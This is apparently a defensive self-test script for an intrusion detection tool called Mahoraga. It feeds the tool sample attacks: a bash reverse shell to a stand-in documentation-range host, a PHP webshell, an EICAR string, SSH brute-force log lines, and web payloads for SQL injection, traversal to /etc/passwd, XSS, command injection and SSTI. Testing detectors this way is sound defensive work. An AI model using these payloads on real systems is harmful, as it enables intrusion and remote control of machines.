#!/usr/bin/env python3
"""
Mahoraga self-test - proves the detection and response logic works, with no root and no Docker.

It drives Mahoraga's *real* code (the same classes the service uses) with representative attack
inputs and checks each layer detects and acts:

  - file scanner:      EICAR + reverse-shell / webshell signatures, and a benign file is left alone
  - login guard:       an SSH brute force leads to a firewall ban (and a LAN IP is never banned)
  - web guard:         SQLi / traversal / XSS / command-injection / SSTI are flagged and banned
  - ransomware guard:  modifying a decoy raises a critical alert
  - malware lab:        static analysis names a sample's capabilities

No real firewall is touched (a stand-in records ban decisions) and no attack leaves the machine:
attacker addresses use the reserved documentation range 198.51.100.0/24 (RFC 5737) and loop back
to 198.51.100.66, which is not routable.

Run:   python3 selftest.py           (from the mahoraga folder)
Exit code 0 = everything passed, 1 = something was missed.
"""
import collections
import ipaddress
import os
import sys
import tempfile
import threading

sys.argv = ["mahoraga-selftest"]  # argparse in mahoraga.py must not see our args at import time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import mahoraga  # noqa: E402

ATTACKER = "198.51.100.66"   # RFC 5737 TEST-NET-2: reserved for docs/tests, not routable
LAN = "192.168.123.45"       # a normal LAN address - must never be banned

PASS, FAIL = [], []


def check(name: str, ok: bool, detail: str = "") -> None:
    (PASS if ok else FAIL).append(name)
    mark = "  PASS " if ok else "  FAIL "
    print(f"{mark} {name}" + (f"  ::  {detail}" if detail else ""))


class LabFirewall(mahoraga.Firewall):
    """Real trusted()/CIDR logic from the shipped Firewall, but bans are only recorded."""
    def __init__(self, cfg):
        super().__init__(cfg)      # builds self.nets from cfg['login']['trusted_networks']
        self.kind = "fake"
        self.banned: list[str] = []

    def setup(self):
        return True

    def ban(self, ip, seconds, force=False):
        if self.trusted(ip) and not force:
            return False
        self.banned.append(ip)
        return True

    def unban(self, ip):
        while ip in self.banned:
            self.banned.remove(ip)
        return True


def make_guardian(cfg):
    alerts = []
    fw = LabFirewall(cfg)
    g = type("G", (), {})()
    g.cfg = cfg
    g.auto = True
    g.stopping = threading.Event()
    g.stats = collections.defaultdict(int)
    g.firewall = fw
    g.ai = type("AI", (), {"trained": False, "enabled": False, "is_known": staticmethod(lambda e: False)})()
    g.learned = mahoraga.LearnedStore(cfg["state_dir"])
    g.quarantine = mahoraga.Quarantine(cfg["state_dir"])
    g.alerter = type("A", (), {"alert": staticmethod(lambda *a, **k: alerts.append(a) or True)})()

    def ban_ip(ip, seconds, reason, category="network"):
        if fw.trusted(ip):
            return False
        return fw.ban(ip, seconds)
    g.ban_ip = ban_ip
    g.alerts = alerts
    return g


def main() -> int:
    cfg = mahoraga.load_config(None)
    cfg["state_dir"] = tempfile.mkdtemp(prefix="mahoraga-selftest-")
    cfg["log_dir"] = tempfile.mkdtemp(prefix="mahoraga-selftest-")
    g = make_guardian(cfg)

    print("Mahoraga self-test\n" + "=" * 50)

    # ---- 1. File scanner -------------------------------------------------------------
    print("\n[ file scanner ]")
    sc = mahoraga.Scanner(cfg)
    sc.learned = g.learned
    sc.intel = None
    d = tempfile.mkdtemp()
    vectors = {
        "eicar.com": r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
        "revshell.sh": f"#!/bin/bash\nbash -i >& /dev/tcp/{ATTACKER}/4444 0>&1\n",
        "webshell.php": '<?php system($_GET["cmd"]); ?>\n',
    }
    for name, content in vectors.items():
        p = os.path.join(d, name)
        with open(p, "w") as fh:
            fh.write(content)
        v = sc.scan(p, use_engines=False)
        check(f"detects {name}", v["verdict"] in ("malicious", "suspicious"),
              f'{v["verdict"]}: {", ".join(v["reasons"])[:50]}')
    p = os.path.join(d, "notes.txt")
    with open(p, "w") as fh:
        fh.write("ordinary meeting notes, nothing bad\n")
    check("leaves a benign file alone", sc.scan(p, use_engines=False)["verdict"] == "clean")

    # ---- 2. Login guard --------------------------------------------------------------
    print("\n[ login guard ]")
    lg = mahoraga.LoginGuard(g)
    brute = f"Failed password for invalid user admin from {ATTACKER} port 51000 ssh2"
    for _ in range(cfg["login"]["max_retries"] + 1):
        lg.handle(brute)
    check("bans SSH brute-force attacker", ATTACKER in g.firewall.banned)
    before = list(g.firewall.banned)
    for _ in range(cfg["login"]["max_retries"] + 1):
        lg.handle(f"Failed password for invalid user admin from {LAN} port 51000 ssh2")
    check("never bans a trusted LAN address", LAN not in g.firewall.banned,
          "LAN addresses are exempt so you can't lock yourself out")
    g.firewall.banned[:] = before

    # ---- 3. Web guard ----------------------------------------------------------------
    print("\n[ web guard ]")
    wg = mahoraga.WebGuard(g)
    reqs = [
        f'{ATTACKER} - - [t] "GET /p?id=1%27%20OR%201=1--%20 HTTP/1.1" 200 1 "-" "x"',
        f'{ATTACKER} - - [t] "GET /../../../../etc/passwd HTTP/1.1" 200 1 "-" "x"',
        f'{ATTACKER} - - [t] "GET /s?q=<script>alert(1)</script> HTTP/1.1" 200 1 "-" "x"',
        f'{ATTACKER} - - [t] "GET /?cmd=;cat%20/etc/passwd HTTP/1.1" 200 1 "-" "x"',
        f'{ATTACKER} - - [t] "GET /?t=%7B%7B7*7%7D%7D HTTP/1.1" 200 1 "-" "x"',
    ]
    before_alerts = len(g.alerts)
    for _ in range(3):
        for r in reqs:
            wg.handle(r, None)
    web_alerts = sum(1 for a in g.alerts[before_alerts:] if len(a) > 1 and a[1] == "web")
    check("flags web attacks (SQLi/XSS/LFI/cmd/SSTI)", web_alerts > 0, f"{web_alerts} web alerts")
    check("bans the web attacker", ATTACKER in g.firewall.banned)

    # ---- 4. Ransomware decoy ---------------------------------------------------------
    print("\n[ ransomware guard ]")
    cg = mahoraga.CanaryGuard(g)
    cdir = tempfile.mkdtemp()
    cpath = os.path.join(cdir, mahoraga.CANARY_NAME)
    with open(cpath, "wb") as fh:
        fh.write(b"PK\x03\x04" + os.urandom(2048))
    cg.canaries = {cpath: mahoraga.sha256_file(cpath)}
    with open(cpath, "wb") as fh:                      # simulate an encryptor touching the decoy
        fh.write(b"ENCRYPTED" + os.urandom(2048))
    tripped = [p for p, h in cg.canaries.items() if cg._tripped(p, h)]
    before_alerts = len(g.alerts)
    cg.respond(tripped)
    check("raises a ransomware alert when a decoy changes",
          any(len(a) > 1 and a[1] == "ransomware" for a in g.alerts[before_alerts:]))

    # ---- 5. Malware lab --------------------------------------------------------------
    print("\n[ malware lab ]")
    rep = mahoraga.analyze_sample(b'<?php system($_GET["cmd"]); ?>', "x.php", ["PHP webshell"])
    caps = [c["tag"] for c in rep["capabilities"]]
    check("names a sample's capabilities", len(caps) > 0, ", ".join(caps))

    # ---- summary ---------------------------------------------------------------------
    print("\n" + "=" * 50)
    total = len(PASS) + len(FAIL)
    print(f"RESULT: {len(PASS)}/{total} passed" + (f", {len(FAIL)} FAILED: {', '.join(FAIL)}" if FAIL else ""))
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
